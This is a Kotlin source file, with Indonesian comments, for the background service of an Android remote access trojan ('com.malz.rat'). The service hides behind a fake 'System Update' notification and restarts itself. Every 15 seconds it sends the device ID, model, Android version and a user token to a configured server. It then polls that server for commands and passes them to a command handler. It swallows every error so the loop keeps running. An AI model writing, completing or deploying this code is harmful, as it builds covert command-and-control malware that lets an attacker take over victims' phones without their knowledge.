package com.malz.rat

import android.app.*
import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.IBinder
import android.os.PowerManager
import android.provider.Settings
import androidx.core.app.NotificationCompat
import kotlinx.coroutines.*
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONObject
import java.util.concurrent.TimeUnit

class HeartbeatService : Service() {
    // Paksa pake timeout yang jelas & SSL default
    private val client = OkHttpClient.Builder()
        .connectTimeout(15, TimeUnit.SECONDS)
        .readTimeout(15, TimeUnit.SECONDS)
        .writeTimeout(15, TimeUnit.SECONDS)
        .build()
    
    private var job: Job? = null
    private lateinit var deviceId: String

    override fun onCreate() {
        super.onCreate()
        deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID)
        startForeground(1, createNotification())
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        job = CoroutineScope(Dispatchers.IO).launch {
            while (isActive) {
                try {
                    sendHeartbeat()
                    checkCommand()
                } catch (e: Exception) {
                    // Abaikan error biar loop tetep jalan
                }
                delay(15000) // 15 detik polling
            }
        }
        return START_STICKY
    }

    private fun createNotification(): Notification {
        val channelId = "rat_channel"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(channelId, "System Service", NotificationManager.IMPORTANCE_LOW)
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
        return NotificationCompat.Builder(this, channelId)
            .setContentTitle("System Update")
            .setContentText("Menjalankan layanan latar belakang...")
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setPriority(NotificationCompat.PRIORITY_LOW)
            .build()
    }

    private fun sendHeartbeat() {
        val json = JSONObject().apply {
            put("token", BuildConfig.USER_TOKEN)
            put("device_id", deviceId)
            put("hostname", Build.MODEL)
            put("model", Build.MANUFACTURER + " " + Build.MODEL)
            put("android_ver", Build.VERSION.RELEASE)
        }
        val body = json.toString().toRequestBody("application/json".toMediaType())
        // Maksa pakai HTTPS
        val req = Request.Builder().url(BuildConfig.SERVER_URL + "/api/device/heartbeat").post(body).build()
        try { client.newCall(req).execute().close() } catch (e: Exception) {}
    }

    private fun checkCommand() {
        val url = BuildConfig.SERVER_URL + "/api/device/poll/" + deviceId
        val req = Request.Builder().url(url).build()
        try {
            client.newCall(req).execute().use { res ->
                if (res.isSuccessful) {
                    val body = res.body?.string() ?: return
                    val json = JSONObject(body)
                    if (json.has("command_id") && !json.isNull("command_id")) {
                        val cmdId = json.getInt("command_id")
                        val cmd = json.getString("command")
                        CommandHandler(this, deviceId, cmdId, client).execute(cmd)
                    }
                }
            }
        } catch (e: Exception) {}
    }

    override fun onBind(intent: Intent?): IBinder? = null
    override fun onDestroy() { job?.cancel(); super.onDestroy() }
}
